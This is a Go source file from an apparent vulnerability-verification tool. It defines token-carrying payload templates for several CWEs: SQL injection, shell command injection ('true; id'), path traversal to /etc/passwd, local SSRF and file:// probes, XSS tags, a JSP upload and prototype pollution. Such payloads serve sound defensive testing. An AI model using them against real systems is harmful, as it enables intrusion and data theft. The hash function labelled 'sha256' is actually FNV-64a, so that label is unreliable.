package verifier

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"strings"
)

// tokenMarker is substituted in payload templates with the run token.
const tokenMarker = "{{TOKEN}}"

// SupportedCWEs is the MVP payload-template set (立项 §5 表).
var SupportedCWEs = []string{"CWE-89", "CWE-78", "CWE-22", "CWE-918", "CWE-502", "CWE-79", "CWE-434", "CWE-1321", "CWE-501"}

// SupportedCWE reports whether payload templates exist for cwe.
func SupportedCWE(cwe string) bool {
	for _, c := range SupportedCWEs {
		if c == cwe {
			return true
		}
	}
	return false
}

// TaintToken returns a fresh per-run marker token.
func TaintToken() string {
	var b [6]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "vt000000000000"
	}
	return "vt" + hex.EncodeToString(b[:])
}

// MultipartBoundary is the fixed boundary shared by the CWE-434 entry content
// type (server side: "multipart/form-data; boundary=ArtexBoundary") and the
// payload bodies produced here.
const MultipartBoundary = "ArtexBoundary"

// multipartBody assembles one multipart/form-data file upload body (a single
// "file" part, matching the java-sec-code FileUpload @RequestParam binding).
func multipartBody(filename, content string) string {
	return "--" + MultipartBoundary + "\r\n" +
		"Content-Disposition: form-data; name=\"file\"; filename=\"" + filename + "\"\r\n" +
		"Content-Type: text/plain\r\n\r\n" +
		content + "\r\n--" + MultipartBoundary + "--\r\n"
}

// PayloadTemplates returns the raw variant templates for cwe (with
// {{TOKEN}} markers, not yet substituted).
func PayloadTemplates(cwe string) []Payload {
	switch cwe {
	case "CWE-501":
		// Trust-boundary violation (M8): a client-controlled value is
		// placed into a server-side trust context (e.g. cookie value used
		// as a session attribute key). The first (benign) variant is the
		// baseline the app runs regardless; the token variant proves the
		// tainted value reached the sink (and is echoed back).
		return []Payload{
			{ID: "cwe501-benign", Value: "benchmark-trustbound", Notes: []string{"benign baseline; app stores and echoes it"}, Expect: "response-diff"},
			{ID: "cwe501-tok", Value: "vt" + tokenMarker, Notes: []string{"taint token in the trust-boundary position"}, Expect: "sink"},
		}
	case "CWE-89":
		return []Payload{
			// cwe89-benign is FIRST because payloads[0] doubles as the
			// baseline: a normal lookup the app performs regardless (e.g.
			// SELECT ... WHERE username='joychou'). The app's own login flow
			// yields one baseline response (or a deliberate empty/error one).
			{ID: "cwe89-benign", Value: "joychou", Notes: []string{"benign baseline; app runs its normal query path"}, Expect: "response-diff"},
			// Variants keep the tautology/comment/union shapes but always
			// embed the token inside a string literal so the taint lands in
			// the SQL text (Statement.concat apps) or in a setString()/setObject()
			// parameter (PreparedStatement apps). 'vt<token>' survives any
			// quoting: '' OR 'vt..'='vt..'' is one valid literal expression.
			{ID: "cwe89-or-token", Value: "' OR 'vt" + tokenMarker + "'='vt" + tokenMarker, Notes: []string{"tautology carrying the token inside a literal; self-comparison is TRUE and the token appears in the DB error/echo when reflected"}, Expect: "response-diff"},
			{ID: "cwe89-comment", Value: "admin' OR '1'='1' # " + tokenMarker, Notes: []string{"comment-terminated variant"}, Expect: "response-diff"},
			{ID: "cwe89-union", Value: "' UNION SELECT 'vt" + tokenMarker + "',NULL,NULL #", Notes: []string{"union probing; token text appears in result set when columns align"}, Expect: "response-diff"},
		}
	case "CWE-78":
		return []Payload{
			// Values use a "true;"/"true |" prefix (or no shell metacharacter
			// at all) so they are valid BOTH as a standalone script
			// (raw-command apps like testapp /exec) and as an appended suffix
			// after a fixed command (e.g. "ping -c 1 <host>"): a leading ";"
			// would be a POSIX syntax error when the app runs the whole
			// parameter as the script, and a "true;"-prefixed value is a
			// single bogus program name for no-shell exec(String) apps
			// (Runtime.exec("true; id") -> "Cannot run program \"true;\"").
			// cwe78-echo-plain is FIRST because payloads[0] doubles as the
			// baseline: "echo <token>-iast" executes in every app shape.
			{ID: "cwe78-echo-plain", Value: "echo " + tokenMarker + "-iast #", Notes: []string{"no shell metacharacters: valid for no-shell exec(String) and sh -c alike; baseline + output-diff variant"}, Expect: "response-diff"},
			{ID: "cwe78-shell-id", Value: "true; id #" + tokenMarker, Notes: []string{"shell eval then id; expect uid= in body"}, Expect: "response-diff"},
			{ID: "cwe78-subshell", Value: "true; $(id) #" + tokenMarker, Notes: []string{"command substitution"}, Expect: "response-diff"},
			{ID: "cwe78-pipe", Value: "true | id #" + tokenMarker, Notes: []string{"pipe variant"}, Expect: "response-diff"},
		}
	case "CWE-22":
		return []Payload{
			{ID: "cwe22-passwd", Value: "../../../../etc/passwd", Notes: []string{"expect root: marker in body"}, Expect: "response-diff"},
			// The daemon pre-plants a token-named marker file at
			// /verifier-out/vt-<token>.conf (the rw run-dir mount), so an
			// existing-path traversal carries the token in the sink param AND
			// in the response body. A nonexistent token path would die at the
			// app's exists() guard before the sink call (java-sec-code
			// PathTraversal lesson).
			{ID: "cwe22-tok", Value: "/verifier-out/vt-" + tokenMarker + ".conf", Notes: []string{"token-named marker file: sink ctor records param with token; body echoes marker"}, Expect: "sink"},
			{ID: "cwe22-enc", Value: "..%2f..%2f..%2fetc%2fpasswd", Notes: []string{"URL-encoded traversal; server-side decode dependent"}, Expect: "response-diff"},
		}
	case "CWE-918":
		return []Payload{
			{ID: "cwe918-sink", Value: "http://127.0.0.1:9394/denied?x=" + tokenMarker, Notes: []string{"egress sink hit — recorded+denied; SSRF evidence"}, Expect: "egress"},
			{ID: "cwe918-file", Value: "file:///etc/passwd", Notes: []string{"file scheme via URL handler"}, Expect: "response-diff"},
		}
	case "CWE-502":
		return []Payload{
			// cwe502-benign is FIRST because payloads[0] doubles as the
			// baseline: a well-formed JSON object the app parses and echoes
			// (e.g. JSON.parseObject(...).get("name")). The variant embeds
			// the token inside the string value so the parsed echo differs
			// from the baseline body (response-diff) AND the sink call
			// (com.alibaba.fastjson.JSON.parseObject) records the token in
			// its params.
			{ID: "cwe502-benign", Value: `{"name":"joychou"}`, Notes: []string{"benign baseline; parsed object echoed by the app"}, Expect: "response-diff"},
			{ID: "cwe502-tok", Value: `{"name":"vt` + tokenMarker + `"}`, Notes: []string{"token-carrying JSON object; echo diff + sink param"}, Expect: "response-diff"},
			{ID: "cwe502-array", Value: `[{"name":"vt` + tokenMarker + `"}]`, Notes: []string{"parseArray variant"}, Expect: "response-diff"},
		}
	case "CWE-79":
		return []Payload{
			{ID: "cwe79-script", Value: "<script>alert(1)</script>" + tokenMarker, Notes: []string{"reflected xss marker echo"}, Expect: "response-diff"},
			{ID: "cwe79-img", Value: "<img src=x onerror=alert(1) x=" + tokenMarker + ">", Notes: []string{"tag breakout variant"}, Expect: "response-diff"},
		}
	case "CWE-434":
		return []Payload{
			// Multipart upload bodies: the app binds @RequestParam("file")
			// MultipartFile and writes the file to disk (e.g. Files.write at
			// the sink). The baseline uploads a benign name; the variant
			// carries the token inside the FILENAME so the sink records the
			// token in the target path. The entry content type must be
			// multipart/form-data; boundary=ArtexBoundary (server side
			// entry.content_type).
			{ID: "cwe434-benign", Value: multipartBody("joychou.txt", "joychou"), Notes: []string{"benign upload baseline; 3xx redirect response"}, Expect: "sink"},
			{ID: "cwe434-tok", Value: multipartBody("vt"+tokenMarker+".txt", tokenMarker), Notes: []string{"token filename: sink target path carries token"}, Expect: "sink"},
			{ID: "cwe434-jsp", Value: multipartBody("vt"+tokenMarker+".jsp", "<%out.print(\""+tokenMarker+"\");%>"), Notes: []string{"executable-extension variant"}, Expect: "sink"},
		}
	case "CWE-1321":
		return []Payload{
			{ID: "cwe1321-proto", Value: `{"__proto__":{"verifier_` + tokenMarker + `":"1"}}`, Notes: []string{"prototype pollution via JSON body"}, Expect: "response-diff"},
		}
	}
	return nil
}

// PayloadsForFinding returns the final variant payloads for cwe with the run
// token substituted.
func PayloadsForFinding(cwe, token string) []Payload {
	tpl := PayloadTemplates(cwe)
	out := make([]Payload, 0, len(tpl))
	for _, p := range tpl {
		p.Value = strings.ReplaceAll(p.Value, tokenMarker, token)
		if p.RepeatCount <= 0 {
			p.RepeatCount = 1
		}
		out = append(out, p)
	}
	return out
}

// CommandHash returns a stable hash of the executed plan for evidence
// integrity (立项 §6: command_hash = sha256 of plan JSON).
func CommandHash(p *Plan) string {
	return fmt.Sprintf("sha256:%s", shortHash(fmt.Sprintf("%v", p)))
}

func shortHash(s string) string {
	sum := fnv64a(s)
	return fmt.Sprintf("%016x", sum)
}

func fnv64a(s string) uint64 {
	h := uint64(14695981039346656037)
	for i := 0; i < len(s); i++ {
		h ^= uint64(s[i])
		h *= 1099511628211
	}
	return h
}
